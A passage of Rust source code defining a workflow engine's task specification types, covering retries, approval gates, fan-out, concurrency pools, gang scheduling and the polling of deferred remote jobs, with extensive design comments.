use anyhow::{bail, Result};
use petgraph::{algo::is_cyclic_directed, graph::DiGraph};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap};

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct TaskSpec {
    pub name: String,
    /// Shell/argv to run for a **leaf** task. Empty for a **call** task (one that
    /// invokes a `template` instead of running a container). Exactly one of
    /// `command` / `template` must be set; the template expander
    /// ([`crate::expand`]) rewrites every call task into leaf tasks before the
    /// graph is built, so a persisted/dispatched task always has a `command`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub command: Vec<String>,
    #[serde(default)]
    pub depends_on: Vec<String>,
    pub input: Option<serde_json::Value>,

    // ── Sub-workflow / templating ────────────────────────────────────────────
    // These fields are consumed by the template expander and never persist on a
    // leaf task (skip_serializing_if keeps the stored TaskSpec JSON clean).
    /// Name of the `template` (a reusable sub-DAG declared in `DagSpec.templates`)
    /// this task calls. Makes the workflow call another workflow inline.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub template: Option<String>,
    /// Arguments passed to whatever this task calls — values may reference the
    /// caller's scope via `{{ name }}`.
    ///
    /// Two callees, one field, because it is one idea:
    ///
    ///   * with `template:` they fill the template's parameters, inline, and
    ///     are consumed by the expander.
    ///   * with `type: workflow` they become the **child run's** parameters
    ///     (#23). Unlike the template case these *survive* expansion, because
    ///     the child run does not exist until the engine dispatches the trigger.
    ///     Without them a trigger can only hand the child constants, so every
    ///     run of a child workflow is identical — which is what made a repeating
    ///     trigger unable to tell one conversation from another.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub arguments: BTreeMap<String, String>,
    /// A step dagron knows (`csv-clean`, or `csv-clean@1` to pin what `with:`
    /// means) that this leaf runs: the step supplies the command and the
    /// image, and [`TaskSpec::with`] configures it. See [`crate::steps`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub step: Option<String>,
    /// A step task's configuration, as structure: checked by the step's own
    /// rules at expansion and handed to its process as JSON in
    /// [`crate::steps::WITH_ENV`]. Never on a stored leaf.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub with: Option<serde_json::Value>,
    /// Fan-out: expand the call once per item. `{{ item }}` (and `{{ item.key }}`
    /// for object items) substitutes within the expansion — the map/`withItems`
    /// pattern.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub with_items: Option<Vec<serde_json::Value>>,
    /// Fan-out from a parameter holding a JSON array string (the `withParam`
    /// pattern) — e.g. `with_param: "{{ shards }}"`. Resolved like `with_items`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub with_param: Option<String>,
    /// Fan-out over an **upstream task's output**, resolved at run time rather
    /// than at expansion — `with_output_of: list-partitions`.
    ///
    /// The other two fan-outs are decided by the expander before anything runs,
    /// which is what lets `budget:` refuse a blow-up at submit. This one cannot
    /// be: at expansion time the producer has not run, so there is no list. The
    /// task is created as **one** row that never executes; when its
    /// dependencies are satisfied it parks (`status = 'running'`, no lease —
    /// the same shape as every other park), and a reconcile sweep reads the
    /// producer's trimmed stdout, parses a JSON array, and inserts one
    /// instance row per element. The parked row then stands as the join point
    /// its dependents were already wired to, so nothing is re-parented
    /// mid-run.
    ///
    /// The named task must be in `depends_on` — the same rule a runtime
    /// `when:` output reference carries, and for the same reason: an output
    /// you are not guaranteed to have is not an input.
    ///
    /// An empty array is **not** an error here, unlike `with_items: []`. At
    /// expansion an empty list is an authoring mistake; at run time "there was
    /// nothing to process" is a result, so the barrier simply succeeds with
    /// zero instances.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub with_output_of: Option<String>,
    /// Conditional guard, e.g. `"{{ depth }} > 0"`. When it evaluates false the
    /// task (and any sub-DAG it would expand to) is skipped. This is what lets a
    /// recursive template terminate.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub when: Option<String>,
    /// Human-readable label template for fan-out instances, e.g.
    /// `instance_key: "{{ item.region }}"`. When set on a `with_items` /
    /// `with_param` / `with_output_of` task, each expanded instance is named
    /// `<task>.<rendered-label>` instead of `<task>.<index>` — a readable
    /// display name for fan-out instances. Consumed at
    /// expansion; never persists on a leaf. Labels are sanitized to
    /// `[A-Za-z0-9_-]` and must be unique within the fan-out.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub instance_key: Option<String>,
    /// When this task runs relative to its dependencies' outcomes.
    /// One of `all_success` (default),
    /// `all_done`, `one_failed`, `all_failed`, `none_failed`. `None` = the
    /// default `all_success`. Lets a task be a cleanup join (`all_done`) or a
    /// failure handler (`one_failed`) instead of being skipped when a
    /// dependency fails.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub trigger_rule: Option<String>,
    /// Lifecycle hook: `on_exit` runs this task once
    /// every non-hook task is terminal (a finalizer/notifier); `on_failure` runs
    /// it only when the run is failing. Sugar over trigger rules — the task is
    /// auto-wired to depend on every non-hook task with the matching rule
    /// (`all_done` / `one_failed`), so it needs no explicit `depends_on`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub hook: Option<String>,
    /// When true, this task failing does **not** fail the run (an optional /
    /// best-effort step). The task still shows as
    /// `failed` and still skips its `all_success` dependents; use a downstream
    /// `trigger_rule` if they should proceed regardless.
    #[serde(default, skip_serializing_if = "is_false")]
    pub allow_failure: bool,
    /// Task kind. `type: approval` makes this a **human approval gate**
    /// (fast-win #19): when its dependencies are
    /// satisfied it parks in `awaiting_approval` instead of running a command, and
    /// waits for an operator to approve (→ succeeds) or reject (→ fails, skipping
    /// `all_success` downstream) via the API, or for `approval_timeout_secs` to
    /// auto-resolve it. `None`/`"task"` = an ordinary command task.
    #[serde(default, rename = "type", skip_serializing_if = "Option::is_none")]
    pub task_type: Option<String>,
    /// For a `type: workflow` task (#23): the name of the **registered workflow**
    /// to trigger. The engine submits that workflow as a child run when this task
    /// is reached and parks the task until the child run is terminal — succeeding
    /// with it (child succeeded) or failing with it (child failed/cancelled).
    /// Required for (and only valid on) a `type: workflow` task.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workflow: Option<String>,
    /// For a `type: wait` task (#27): a deferrable time sensor. The task parks
    /// with **no worker slot held** until the deadline, then succeeds. See
    /// [`WaitSpec`]. Required for (and only valid on) a `type: wait` task.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub wait: Option<WaitSpec>,
    /// For a `type: agent` task: the conversation to message and wait on
    /// ([`AgentCall`]). The engine appends the message to the agent's
    /// conversation and parks the task, with no worker slot held, until the
    /// agent's handler answers that message's turn; its answer is the task's
    /// output. Required for (and only valid on) a `type: agent` task.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub agent: Option<AgentCall>,
    /// For a `type: approval` task: seconds to wait before the timeout default is
    /// applied. `None` = wait indefinitely for a human.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub approval_timeout_secs: Option<u64>,
    /// What an expired approval defaults to — `"approve"` or `"reject"` (default
    /// `"reject"`: absent a human decision, a gate fails safe).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub approval_on_timeout: Option<String>,
    /// For a `type: approval` task: what the approver is being asked to decide,
    /// shown beside the gate in the approvals worklist. Templates at expansion
    /// (`{{ params.* }}`), so `"Apply {{ stack }} to production?"` names the
    /// stack. Text only — it is never executed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub approval_message: Option<String>,
    /// For a `type: approval` task: artifacts the approver should read before
    /// deciding, each `<task>/<name>` — the same key the artifact API serves
    /// (`/api/runs/{run}/artifacts/<task>/<name>`) and the same layout a task
    /// gets by writing `$DAGRON_ARTIFACTS/<task>/<name>`. Templates at expansion.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub approval_show: Vec<String>,
    /// For a `type: approval` task: artifacts (`<task>/<name>`, as above) whose
    /// exact bytes this approval covers. They are shown like `approval_show`,
    /// and the gateway refuses an approval that does not carry the sha256 of
    /// each one as it now stands, so a plan changed after review cannot be
    /// approved unseen. On approval the digests are written to
    /// `$DAGRON_ARTIFACTS/<gate>/approved.sha256` for downstream tasks to
    /// check with `sha256sum -c`. Enforced by the gateway only.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub binds: Vec<String>,
    /// For a `type: approval` task: who may decide it. Each entry is an
    /// identity (the approver's email, or their subject when the session has
    /// none) or `group:<name>`; matching is case-insensitive. Empty = any
    /// authenticated user, as before. Enforced by the authenticated gateway;
    /// the engine's own management API has no caller identity to check.
    /// Templates at expansion.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub approvers: Vec<String>,
    /// For a `type: approval` task: the identity that triggered the run may not
    /// decide it (separation of duties). Runs with no recorded triggerer
    /// (schedules, dataset fires) have nobody to exclude.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub not_triggerer: bool,
    /// How many times this task may be attempted before it is marked failed.
    /// 1 = no retries (default). Must be ≥ 1.
    #[serde(default = "default_max_attempts")]
    pub max_attempts: u32,
    /// Base delay in seconds between retries. Actual delay = retry_delay_secs * 2^(attempt-1).
    /// 0 = immediate retry.
    #[serde(default)]
    pub retry_delay_secs: u64,
    /// Upper bound in seconds on the exponential retry backoff. Without it the
    /// delay doubles unbounded (up to 2^10 doublings); with it the computed
    /// delay is clamped to `min(delay, retry_max_delay_secs)` — the
    /// retry-backoff ceiling.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retry_max_delay_secs: Option<u64>,
    /// Whether a task killed by its `timeout_secs` deadline is retried. Defaults
    /// to `true` (a timeout is a failure like any other). Set `false` when a
    /// deadline kill is unlikely to succeed on re-run (Airflow #9232) — the task
    /// then fails immediately on timeout instead of burning the rest of its
    /// `max_attempts`. Timeout-only: non-zero exits and backend errors still
    /// retry. Falls back to [`TaskDefaults::retry_on_timeout`], then `true`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retry_on_timeout: Option<bool>,
    /// Per-fault-class attempt budgets — how many attempts this task gets
    /// *given what broke*.
    ///
    /// `max_attempts` spends the same budget on every failure, which is why
    /// teams wrap schedulers in bespoke retry bash: an ECC error and a NaN loss
    /// draw from the same three attempts, so infra faults give up too early and
    /// application faults burn GPU-hours proving a determinism nobody doubted.
    ///
    /// ```yaml
    /// retry_budgets:
    ///   gpu-ecc: 8          # the node broke; try elsewhere, liberally
    ///   fabric-ib: 8
    ///   nan-loss: 0         # never again — the next attempt diverges too
    ///   checkpoint-corrupt: 0
    /// ```
    ///
    /// Keys are [`crate::fault::FaultClass`] strings and are validated at parse
    /// (an unknown key is a typo that would silently never fire, so it is a
    /// hard error rather than a shrug). A class with no entry falls back to its
    /// disposition default, then to `max_attempts` — see
    /// [`crate::models::effective_budget`]. `0` means the attempt that just ran
    /// was the last one.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub retry_budgets: std::collections::BTreeMap<String, u32>,
    /// Per-task subprocess timeout in seconds. Falls back to the 25 s hard limit when absent
    /// (15 minutes, [`LONG_CALL_TIMEOUT_SECS`], for a `dagron-step-mcp` command and for a
    /// `type: agent` task's wait for its answer).
    pub timeout_secs: Option<u64>,
    /// Docker image for this task. Used by DockerExecutor; ignored by LocalExecutor.
    /// If absent, DockerExecutor falls back to its configured default image.
    pub docker_image: Option<String>,
    /// When the executor fetches the task's image: see [`ImagePullPolicy`].
    /// Absent, the Docker executor pulls an image its host lacks, and on
    /// Kubernetes the kubelet's own default applies.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub image_pull_policy: Option<ImagePullPolicy>,
    /// Environment variables injected into the task container. Honoured by the
    /// Local (subprocess), Docker, and Kubernetes executors. This is how a
    /// parameterised task image (e.g. the load-test ETL image) is told what to do
    /// — object size, sleep/CPU/mem profile, S3 bucket, DB DSN, etc.
    #[serde(default)]
    pub env: Vec<EnvVar>,
    /// The **environment** this task's secrets come from, in place of the
    /// workflow's own (`environment:` at the top): its
    /// `value_from: {secret: NAME}` entries are resolved from that one's
    /// store at dispatch. Whether the run may use it is that environment's
    /// policy to say ([`crate::envpolicy`]). So a pipeline's deploy job
    /// can read a deploy environment's secrets while its other jobs name none.
    ///
    /// The workflow's variables (`{{ env.NAME }}`) are still the workflow's
    /// own environment's: they are put in when the run is made, before there
    /// are tasks to ask.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub environment: Option<String>,
    /// Per-task CPU/memory `requests`/`limits` applied to the task **pod** so the
    /// Kubernetes scheduler packs pods realistically (pod headroom, eviction, and
    /// OOMKill become observable). Ignored by the Local and Docker executors.
    pub resources: Option<ResourceRequirements>,
    /// ServiceAccount for the task pod — the IRSA seam. Annotating this SA with an
    /// `eks.amazonaws.com/role-arn` lets task pods assume an IAM role and reach S3
    /// (extract/load) without static credentials. Kubernetes executor only.
    pub service_account: Option<String>,
    /// Which **runner class** (pool of scheduler replicas) may claim this task.
    /// Schedulers started with `RUNNER_CLASSES=a,b` claim only tasks in those
    /// classes; unset schedulers claim everything. Falls back to the DAG-level
    /// [`DagSpec::runner_class`], then to `"default"`. Lowercase
    /// `[a-z0-9_-]`, max 64 chars.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runner_class: Option<String>,
    /// Dispatch **priority** (Airflow `priority_weight` / Argo Kueue analog).
    /// Among the tasks that are `ready` at the same moment, a scheduler claims
    /// higher-priority tasks first (`ORDER BY priority DESC, scheduled_at`), so a
    /// latency-sensitive branch jumps a deep backlog of low-priority work. Any
    /// signed integer; `0` is the default. Falls back to the DAG-level
    /// [`TaskDefaults::priority`] when a task leaves it at `0`. Priority breaks
    /// ties only — it never lets a task run before its dependencies, and it
    /// persists on the row so a retry / lease recovery keeps its place.
    #[serde(default)]
    pub priority: i64,
    /// Named **concurrency pool** this task draws a slot from (parity fast-win
    /// #21 — Airflow pools / Argo Kueue). A scheduler claims a pooled task only
    /// while fewer than the pool's configured capacity are already running in it
    /// (capacities come from the `POOLS` env, e.g. `POOLS=etl:4`); an over-budget
    /// task simply waits in `ready` until a slot frees — no run is dropped. A
    /// pool with no configured capacity is unlimited. Falls back to
    /// [`TaskDefaults::pool`]. `None` = unpooled (unlimited). Lowercase
    /// `[a-z0-9_-]`, max 64 chars.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pool: Option<String>,
    /// Result **memoization** (parity fast-win #22 — Argo memoization / Prefect
    /// task caching). When set, a successful run stores its output keyed by
    /// `(workflow, task, resolved cache key)`; a later task with the same key
    /// reuses that output and skips execution entirely. The key templates
    /// resolve at expansion, so `{{ scheduled_time }}` / `{{ params.* }}` make a
    /// backfill reproducible. `None` = always run. See [`CacheSpec`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cache: Option<CacheSpec>,
    /// Loop operator: re-run this task until `until` evaluates true (the
    /// poll-until-done pattern). See [`RepeatSpec`]. Evaluated by the engine
    /// each time the task *succeeds*; failures still follow the normal
    /// retry/failure path.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repeat: Option<RepeatSpec>,
    /// Hand this task's work to a system dagron does not own (Spark, a
    /// warehouse, any submit-then-poll API) and park the row rather than hold a
    /// worker while it runs. The `command` becomes the submit and prints the
    /// remote handle; a reconcile sweep polls it. See [`DeferSpec`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub defer: Option<DeferSpec>,
    /// **Datasets** this task updates when it succeeds (Airflow `outlets` /
    /// Dagster asset materializations). Each URI is upserted into the `datasets`
    /// registry and appended to the `dataset_events` lineage ledger with the
    /// producing run/task — which is what dataset wait-sensors
    /// (`wait: { dataset: … }`) and dataset-triggered workflows
    /// ([`DagSpec::on_datasets`]) key off. URIs template at expansion
    /// (`{{ params.* }}` / `{{ item }}`), so a fan-out can produce per-shard
    /// datasets. Purely declarative — the engine records the update; moving the
    /// actual bytes is the task's job. Empty = this task produces nothing.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub produces: Vec<String>,
    /// Gang / co-scheduling: expand this task into `size` member instances
    /// (`<name>.0` … `<name>.N-1`) that a gang-aware scheduler claims
    /// **all-or-nothing** (distributed training: N ranks together or none).
    /// See [`GangSpec`]. Leaf command tasks only; incompatible with retries,
    /// `repeat`, approval gates, and template calls.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub gang: Option<GangSpec>,
    /// Engine-internal (populated at run creation on each expanded member —
    /// not for workflow authors): which gang this row belongs to, its rank,
    /// and the gang size. Dispatch injects these as `DAGRON_GANG_ID` /
    /// `DAGRON_GANG_RANK` / `DAGRON_GANG_SIZE` for rendezvous.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub gang_member: Option<GangMember>,
    /// **Trust envelope** for this task — the privileges it runs under, declared
    /// per task rather than per scheduler process. See
    /// [`crate::isolation::IsolationSpec`].
    ///
    /// The engine raises whatever is declared here to the operator's
    /// `DAGRON_TASK_ISOLATION_FLOOR` before dispatch, so a workflow author may
    /// harden a task beyond the floor but never below it — which is what makes
    /// the field safe to expose to authors who are not the operator. The
    /// *effective* envelope is what the Kubernetes executor applies and what a
    /// run attestation records.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub isolation: Option<crate::isolation::IsolationSpec>,
    /// A **workspace**: a directory this task starts in, empty at the start
    /// of each attempt and removed after it (`/workspace` in a container or
    /// pod), with `dagron-ci-exec` installed beside it where the operator set
    /// `DAGRON_CI_EXEC_IMAGE`. `{}` asks for one of no particular size. See
    /// [`crate::workspace`]. Command tasks only.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub workspace: Option<crate::workspace::WorkspaceSpec>,
    /// **Services**: containers this task has beside it for as long as it
    /// runs, each from an image of its own, started before the task and seen
    /// ready, reached by its `name`, and removed with the task. See
    /// [`crate::service`]. Command tasks only, and not on the local
    /// executor.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub services: Vec<crate::service::ServiceSpec>,
    /// **Variables from earlier tasks**: each is given an earlier task's
    /// status or the last line it printed, when this task is claimed. See
    /// [`EnvFrom`]. Command tasks only.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub env_from: Vec<EnvFrom>,
    /// **An identity**: OpenID Connect tokens for the audiences named, which a
    /// cloud's federation trades for credentials. See [`crate::oidc`].
    /// Command tasks of trusted runs, and of an agent's where its
    /// environment's policy says so (`allowed_identity`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub identity: Option<crate::oidc::TaskIdentity>,
    /// **A forge token**: a credential to call the task's repository's forge
    /// with, as `GITHUB_TOKEN`, minted for each attempt by the operator's
    /// token service and revoked after it. See [`crate::forge_token`].
    /// Command tasks with a checkout only.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub forge_token: Option<crate::forge_token::ForgeTokenSpec>,
    /// **A Docker daemon**: one of the task's own, beside it as a service
    /// named `docker`, which it reaches as `DOCKER_HOST`. Where the engine's
    /// operator offers one. See [`crate::docker_daemon`]. Command tasks of
    /// trusted runs only.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub docker_daemon: bool,
    /// **Privileged**: the task's own container runs privileged, root on its
    /// host with every device and capability. Where the engine's operator
    /// allows it, on a dedicated pool, which the task reaches by its
    /// `runner_class`. See [`crate::privileged`]. Command tasks of trusted
    /// runs only.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub privileged: bool,
    /// **The model tokens it may spend**: what it reserves of a token budget
    /// (`budget: { tokens }`, its run's and its parent runs') each time it is
    /// dispatched, given back as what it reports it spent once it ends (a
    /// line `dagron::tokens=<n>` of its output; [`crate::tokens`]). A task
    /// that names none is not held by a budget, and what it reports is
    /// still counted. Command tasks only. Must be >= 1.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tokens: Option<u64>,
    /// **Its run's artifacts over dagron-api's API**: for a task that does not
    /// see the store's directory (in a container, a pod, on a remote
    /// runner), `DAGRON_ARTIFACTS_API` and a credential of its attempt's
    /// own, `DAGRON_ARTIFACTS_TOKEN`, with which it reads its run's artifacts
    /// and writes its own while it runs. See [`crate::artifact_api`].
    /// Command tasks only.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub artifact_api: bool,
}

/// The wall clock of a task that waits on a model or a tool where it names
/// no `timeout_secs` of its own: a `type: agent` task's wait for its answer,
/// and a task whose command is `dagron-step-mcp`. 15 minutes, under
/// DAGRON_MAX_TASK_TIMEOUT_SECS as every default is.
pub const LONG_CALL_TIMEOUT_SECS: u64 = 900;

/// `gang:` — all-or-nothing co-scheduling for one task (see [`TaskSpec::gang`]).
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct GangSpec {
    /// Number of member instances (≥ 2); each runs the same command with its
    /// rank in `DAGRON_GANG_RANK`.
    pub size: u32,
}

/// Engine-stamped gang membership of one expanded member row.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct GangMember {
    pub id: String,
    pub rank: u32,
    pub size: u32,
}

/// `repeat:` — run a task repeatedly until a condition on its own output holds.
///
/// After each successful execution the engine evaluates `until` with
/// `{{ output }}` (the task's stdout, trimmed) and `{{ attempt }}` (the
/// 1-based iteration count) bound; the same expression grammar as `when:`
/// (one binary comparison or a bare truthy value). True → the task succeeds
/// and the DAG proceeds. False → the task is re-queued after `delay_secs`,
/// up to `max_iterations` total executions, after which it **fails** (a
/// condition that never came true is an error, not a success).
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct RepeatSpec {
    /// Condition ending the loop, e.g. `"{{ output }} == done"`.
    pub until: String,
    /// Total execution budget (≥ 1). Bounded on purpose — an unbounded loop
    /// wedges a run forever.
    pub max_iterations: u32,
    /// Seconds to wait between iterations (default 0 = immediate).
    #[serde(default)]
    pub delay_secs: u64,
}

/// What `repeat:` decides after one successful iteration.
///
/// A value rather than inline control flow because **two paths now ask**: an
/// executor reporting a finished command, and the reconcile sweep resolving a
/// sub-workflow trigger whose child run has gone terminal. Those paths share no
/// machinery at all — one holds a worker claim and a fence, the other holds a
/// parked row nobody owns — so the only thing that can be shared is the
/// decision itself. Two copies of a loop operator is how the two come to
/// disagree about when a loop is over.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RepeatDecision {
    /// `until` holds — this really was the task's success.
    Done,
    /// Not yet, and iterations remain. Re-queue after `delay_secs`.
    Again { delay_secs: u64 },
    /// Give up. `reason` is what the task's output should record.
    Fail { reason: String },
}

impl RepeatSpec {
    /// Decide what happens after the iteration numbered `iteration` (1-based)
    /// produced `output`.
    ///
    /// `until` sees `{{ output }}` (trimmed) and `{{ attempt }}` (the iteration
    /// number), the same two bindings it has always seen. Running out of
    /// iterations is a **failure**, not a success: a condition that never came
    /// true is an error, and reporting it as success would hand the next task a
    /// result the loop never actually reached.
    pub fn decide(&self, output: &str, iteration: i64) -> RepeatDecision {
        let mut ctx = BTreeMap::new();
        ctx.insert("output".to_string(), output.trim().to_string());
        ctx.insert("attempt".to_string(), iteration.to_string());
        match crate::expand::eval_when(&crate::expand::substitute(&self.until, &ctx)) {
            Ok(true) => RepeatDecision::Done,
            Ok(false) if iteration < i64::from(self.max_iterations) => {
                RepeatDecision::Again { delay_secs: self.delay_secs }
            }
            Ok(false) => RepeatDecision::Fail {
                reason: format!(
                    "repeat.until '{}' not satisfied after {} iterations; last output:\n{}",
                    self.until, iteration, output
                ),
            },
            Err(e) => RepeatDecision::Fail {
                reason: format!("repeat.until '{}' failed to evaluate: {e}", self.until),
            },
        }
    }
}

/// `defer:` — hand this task's work to a system dagron does not own, then park
/// the row instead of holding a worker while that work runs.
///
/// The task's `command` is the **submit**, and nothing else. It runs exactly as
/// any command task does — lease, `max_attempts`, `timeout_secs`, fault
/// classification — and on success prints the remote job's identity as
/// [`HANDLE_PREFIX`]`<handle>` on its last matching stdout line. The engine
/// then parks the row: claim dropped, lease NULLed, `status` still `running`,
/// handle on the row. A reconcile sweep polls it to a verdict.
///
/// **`timeout_secs` therefore bounds the submit, not the job.** The job's own
/// ceiling is [`DeferSpec::max_wait_secs`]. Conflating them is the mistake this
/// split exists to prevent: a 25-second default deadline (the executor's
/// `DEFAULT_TASK_TIMEOUT_SECS`) is right for a submit and absurd for a
/// six-hour Spark run.
///
/// Why the park is safe across a crash: `recover_expired_leases` filters
/// `lease_expires_at IS NOT NULL`, so a parked row is provably outside the set
/// it can reclaim. Every scheduler can die and the row is untouched; any
/// replica's next sweep resumes the poll. Nothing resubmits, because nothing
/// re-ran.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct DeferSpec {
    /// Which poller resolves this task — a built-in kind, or one a registered
    /// `ExternalPoller` claims. Routed on, never parsed for meaning.
    pub kind: String,
    /// Seconds between polls (default [`DEFAULT_DEFER_POLL_SECS`]). The floor
    /// is 1: a zero would hot-loop the sweep against someone's API.
    #[serde(default = "default_defer_poll_secs")]
    pub poll_secs: u64,
    /// What one submission of this task costs, **in whatever unit the author
    /// chose**. Default 1, so a run that declares no unit costs bounds a plain
    /// count of submissions.
    ///
    /// The engine never learns what this means. It is not dollars, not
    /// GPU-hours, not anything the engine can verify — it is a number the
    /// author wrote down so that [`RunBudget::external_cost`] can add it up.
    /// A 200-node Spark job and a one-row query both cost 1 until someone says
    /// otherwise, which is exactly the judgement the engine has no way to make.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cost: Option<u64>,
    /// Ceiling on how long the *remote job* may take before the task is failed,
    /// independent of `timeout_secs` (which bounds the submit) and of
    /// `run_timeout_secs` (which bounds the whole run).
    ///
    /// `None` means the run's own deadline is the only bound. That is a
    /// deliberate default rather than a number, because the right ceiling for a
    /// remote job is a property of the job and guessing one would fail exactly
    /// the long workloads the feature exists for. The
    /// `scheduler_external_parked` gauge is how an operator notices a row that
    /// has no ceiling and is not moving.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_wait_secs: Option<u64>,
    /// Poll this job over HTTP: the built-in transport, and the one that
    /// reaches a Databricks run, an EMR Serverless job, a Dataproc batch, a
    /// Livy or Kyuubi session, a YARN application or a SparkApplication CR
    /// without a line of vendor code in dagron. See [`DeferHttpSpec`].
    ///
    /// Consulted only when no registered `ExternalPoller` claims the row's
    /// `kind` — a poller installed for a kind is the more specific thing, and
    /// gets first refusal.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub http: Option<DeferHttpSpec>,
    /// Named connection this task defers through — an org-owned,
    /// access-controlled registry of compute and warehouse endpoints. Not in
    /// the open build; validation refuses it with a signpost naming the open
    /// path (`environment:` variables plus `value_from: { secret: … }`).
    ///
    /// Declared here rather than left unknown on purpose: `DagSpec` carries no
    /// `deny_unknown_fields`, so an unrecognised key is *silently dropped* by
    /// serde. A workflow written against the closed build would otherwise
    /// validate clean here, run, and submit with whatever the task's own env
    /// happened to carry, with no diagnostic anywhere.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub connection: Option<String>,
}

/// `defer.http` — poll a remote job by GETting a status endpoint and reading a
/// verdict out of the JSON it returns.
///
/// This is the whole vendor story, and deliberately so: one adapter reaches
/// Databricks (`runs/get`), EMR Serverless (`GetJobRun`), Dataproc
/// (`batches.get`), Livy, Kyuubi, YARN and a SparkApplication CR, because every
/// one of them answers "is it done?" with a JSON document containing a state
/// field. Vendor API drift then becomes a YAML edit by the person it affects,
/// on their schedule, rather than a dagron release on ours.
///
/// The URL may contain `{{ handle }}`, which the poller replaces with the
/// remote job's identity — the thing the submit printed and the engine parked
/// on. It survives expansion untouched because `expand::substitute` leaves
/// unknown placeholders verbatim, the same mechanism that carries
/// `{{ output }}` into `repeat.until`.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct DeferHttpSpec {
    /// Status endpoint. `http`/`https` only, and `{{ handle }}` expands to the
    /// remote job id.
    pub url: String,
    /// Headers to send. The same shape as a task's `env:`, so a credential
    /// rides as `value_from: { secret: NAME }` and is resolved at poll time
    /// rather than stored in the spec — and is masked in anything the poller
    /// writes back to the task.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub headers: Vec<EnvVar>,
    /// The job finished successfully when this holds, e.g.
    /// `status.applicationState.state == COMPLETED`. See
    /// [`crate::jsonpred`] for the grammar.
    pub succeed_when: String,
    /// …and failed when this does. Optional, because some APIs report failure
    /// as "reached a terminal state that is not success" and the author would
    /// rather write one predicate than two. Without it a job that fails is
    /// bounded by `max_wait_secs` rather than noticed, which is worth saying
    /// out loud: prefer writing it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fail_when: Option<String>,
    /// Dotted path to the vendor's own error text, lifted into the task's
    /// failure reason so `retry_budgets:` and fault classification see what the
    /// remote system actually said. Truncated before it reaches the task's
    /// output — a stack trace in a status document is still a status document.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error_from: Option<String>,
    /// How to stop the remote job when the run is cancelled or `max_wait_secs`
    /// elapses. Without it the built-in transport cannot tear anything down —
    /// it only ever GETs — and the job keeps running, and costing money, after
    /// dagron has stopped watching. Sent with this block's `headers`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cancel: Option<DeferHttpCancel>,
}

/// `defer.http.cancel` — the one request that stops the remote job: a `DELETE`
/// on a SparkApplication, a `POST /runs/cancel` on Databricks. Same story as
/// [`DeferHttpSpec`]: dagron carries the transport, the author carries the vendor.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct DeferHttpCancel {
    /// `http`/`https` only; `{{ handle }}` expands to the remote job id.
    pub url: String,
    /// `DELETE` when omitted. `POST`, `PUT` and `PATCH` are the other verbs a
    /// vendor's cancel is ever spelled with; nothing else is accepted.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub method: Option<String>,
    /// Sent as `application/json`; `{{ handle }}` expands here too.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub body: Option<String>,
}

impl DeferHttpCancel {
    /// The verb to send, upper-cased. Validation has already refused anything
    /// outside [`CANCEL_METHODS`], so callers can pass it straight to reqwest.
